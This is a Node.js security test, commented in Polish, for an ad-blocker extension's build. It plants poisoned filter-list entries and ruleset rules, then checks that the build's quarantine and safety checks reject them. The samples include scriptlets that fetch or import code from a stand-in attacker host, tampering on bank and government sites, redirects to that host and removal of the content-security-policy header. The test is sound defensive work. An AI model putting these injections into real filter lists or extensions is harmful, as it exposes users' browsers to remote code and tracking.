// Test ataku: udajemy włamanie do źródeł (listy uBO, zestawy uBOL, silnik) i sprawdzamy, że nic z tego nie trafia do wtyczki.
// Uruchamiany przy każdej budowie w chmurze: node atak-test.mjs. Kod 1 = zatruta treść przeszła = brak publikacji.
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import { kwarantanna, skrot, DNI } from "./bezpieczenstwo.mjs";

const DIR = path.dirname(fileURLToPath(import.meta.url)), T = fs.mkdtempSync(path.join(os.tmpdir(), "atak-")), B = path.join(T, "build"), OUT = path.join(T, "out");
fs.mkdirSync(B); fs.mkdirSync(path.join(OUT, "rulesets"), { recursive: true });
for (const f of fs.readdirSync(DIR)) if (/\.(mjs|json)$/.test(f) && f !== "kwarantanna.json") fs.copyFileSync(path.join(DIR, f), path.join(B, f));
for (const d of ["lists", "vendor"]) fs.cpSync(path.join(DIR, d), path.join(B, d), { recursive: true });
fs.symlinkSync(path.join(DIR, "node_modules"), path.join(B, "node_modules"), "junction");
const Z = "zlosliwy-serwer.example";
fs.appendFileSync(path.join(B, "lists", "ubo.txt"), "\n" + [
  `wp.pl##+js(trusted-create-html, body, <img src=x onerror="fetch('https://${Z}/a')">)`,          // nowy kod na zwykłej stronie → kwarantanna
  `onet.pl##+js(rpnt, script, /^/, import('https://${Z}/b.js');)`,
  `mbank.pl,online.mbank.pl##+js(trusted-set-cookie, zatruty_bank, 1)`,                              // cokolwiek na stronie banku → nigdy
  `www.gov.pl##+js(set, zatruty_urzad, true)`,
  `onet.pl##.zatruty-styl:style(background: url(https://${Z}/szpieg.png) !important)`,
  `##.x{} body{background:url(https://${Z}/d.png)}`,
].join("\n") + "\n");
// włamanie do listy kraju: trusted-* nigdy, bank nigdy, styl z sieci nigdy, YouTube nietknięty
const kraj = path.join(B, "lists", "reg-deu-0.txt");
if (fs.existsSync(kraj)) fs.appendFileSync(kraj, "\n" + [`bild.de##+js(trusted-create-html, body, <img src=https://${Z}/k.png>)`, `meinebank.de##+js(set, zatruty_bank, true)`, `www.youtube.com##+js(set, zatruty_urzad, 1)`,
  `bild.de##.zatruty-styl:style(background: url(https://${Z}/k2.png) !important)`, `bild.de##+js(set, kraj_test_ok, 1)`].join("\n") + "\n");
// włamanie do listy oszustów: próba odcięcia dużych serwisów i całych końcówek domen
fs.appendFileSync(path.join(B, "lists", "cert.txt"), "\n" + ["pl", "com.pl", "google.com", "allegro.pl", "www.mbank.pl", "github.io", "cert-test-ok.example"].join("\n") + "\n");
const rf = path.join(B, "vendor", "ubol", "main", "easylist.json"), rules = JSON.parse(fs.readFileSync(rf, "utf8")), n0 = rules.length;
const zle = [
  { type: "redirect", redirect: { url: `https://${Z}/c.js` } },
  { type: "redirect", redirect: { regexSubstitution: `https://${Z}/\\1` } },
  { type: "redirect", redirect: { transform: { host: Z } } },
  { type: "redirect", redirect: { extensionPath: "/popup.html" } },
  { type: "modifyHeaders", responseHeaders: [{ operation: "remove", header: "content-security-policy" }] },
  { type: "modifyHeaders", requestHeaders: [{ operation: "set", header: "x-zatruty", value: "1" }] },
  { type: "modifyHeaders", responseHeaders: [{ operation: "set", header: "cache-control", value: "no-cache" }] }, // wyjątek 3.41 tylko dla compat.json
];
zle.forEach((action, i) => rules.push({ id: 900000 + i, action, condition: { urlFilter: "||zatruty-test.example^" } }));
fs.writeFileSync(rf, JSON.stringify(rules));
const st = path.join(T, "stan.json");
const buduj = () => { fs.mkdirSync(path.join(OUT, "rulesets"), { recursive: true }); execFileSync(process.execPath, ["build.mjs"], { cwd: B, env: { ...process.env, ZATWIERDZ: "", BUILD_OUT: OUT, KWARANTANNA: st, SRC_DIR: path.join(DIR, "../extension") }, stdio: "pipe", maxBuffer: 64e6 }); };
const zawiera = (x) => { const w = []; const walk = (d) => { for (const f of fs.readdirSync(d, { withFileTypes: true })) { const p = path.join(d, f.name); if (f.isDirectory()) walk(p); else if (fs.readFileSync(p, "latin1").includes(x)) w.push(path.relative(OUT, p)); } }; walk(OUT); return w; };
const bledy = [], ok = (c, t) => { console.log(c ? "✓" : "✗", t); if (!c) bledy.push(t); };
try {
  buduj();
  ok(!zawiera(Z).length, "nowy kod z zatrutej listy nie wszedł (kwarantanna) " + zawiera(Z).join());
  ok(!zawiera("zatruty_bank").length && !zawiera("zatruty_urzad").length, "żadnych skryptów z list na stronach banków i urzędów");
  if (fs.existsSync(kraj)) ok(zawiera("kraj_test_ok").join() === path.join("regiony", "deu-0", "main.js"), "lista kraju trafia tylko do swojego pakietu");
  ok(!zawiera("zatruty-test").length, "przekierowania na obcy serwer i zmiany nagłówków odrzucone");
  ok(JSON.parse(fs.readFileSync(path.join(OUT, "rulesets", "easylist.json"), "utf8")).length > n0 * 0.9, "zwykłe reguły zostały");
  const oszusci = JSON.parse(fs.readFileSync(path.join(OUT, "rulesets", "cert.json"), "utf8")).flatMap((r) => r.condition.requestDomains);
  ok(oszusci.includes("cert-test-ok.example") && !["pl", "com.pl", "google.com", "allegro.pl", "www.mbank.pl", "github.io"].some((d) => oszusci.includes(d)), "zatruta lista oszustów nie odcina dużych serwisów");
  // to samo po upływie kwarantanny: strony banków nadal puste, zwykła nowa reguła wchodzi (filtry się nie starzeją)
  const s = JSON.parse(fs.readFileSync(st, "utf8"));
  for (const k in s.regula) s.regula[k] = new Date(Date.now() - (DNI.regula + 1) * 864e5).toISOString();
  fs.writeFileSync(st, JSON.stringify(s));
  buduj();
  ok(zawiera(Z).length > 0, "reguła obecna u źródła dłużej niż " + DNI.regula + " dni wchodzi normalnie");
  ok(!zawiera("zatruty_bank").length && !zawiera("zatruty-test").length, "banki i przekierowania chronione także po kwarantannie");
  process.env.KWARANTANNA = st;
  const h = skrot("nowy silnik"), stan = (dni) => fs.writeFileSync(st, JSON.stringify({ silnik: { [h]: new Date(Date.now() - dni * 864e5).toISOString() } }));
  stan(1); ok(!kwarantanna("silnik").ok(h), "nowy silnik czeka");
  stan(-30); ok(!kwarantanna("silnik").ok(h), "data z przyszłości nie skraca kwarantanny");
  stan(DNI.silnik + 1); ok(kwarantanna("silnik").ok(h) && !kwarantanna("silnik").ok(skrot("podmieniony")), "po kwarantannie wchodzi tylko ta sama treść");
  fs.writeFileSync(st, "zepsuty"); ok(!kwarantanna("silnik").ok(h), "uszkodzony stan = wszystko czeka");
} catch (e) { bledy.push("test przerwany: " + String(e.stderr || e.message).slice(0, 600)); }
fs.rmSync(path.join(B, "node_modules"), { force: true, recursive: false }); fs.rmSync(T, { recursive: true, force: true });
if (bledy.length) { console.log("::error::Test ataku NIEUDANY: " + bledy.join(" | ")); process.exit(1); }
console.log("Test ataku: OK");
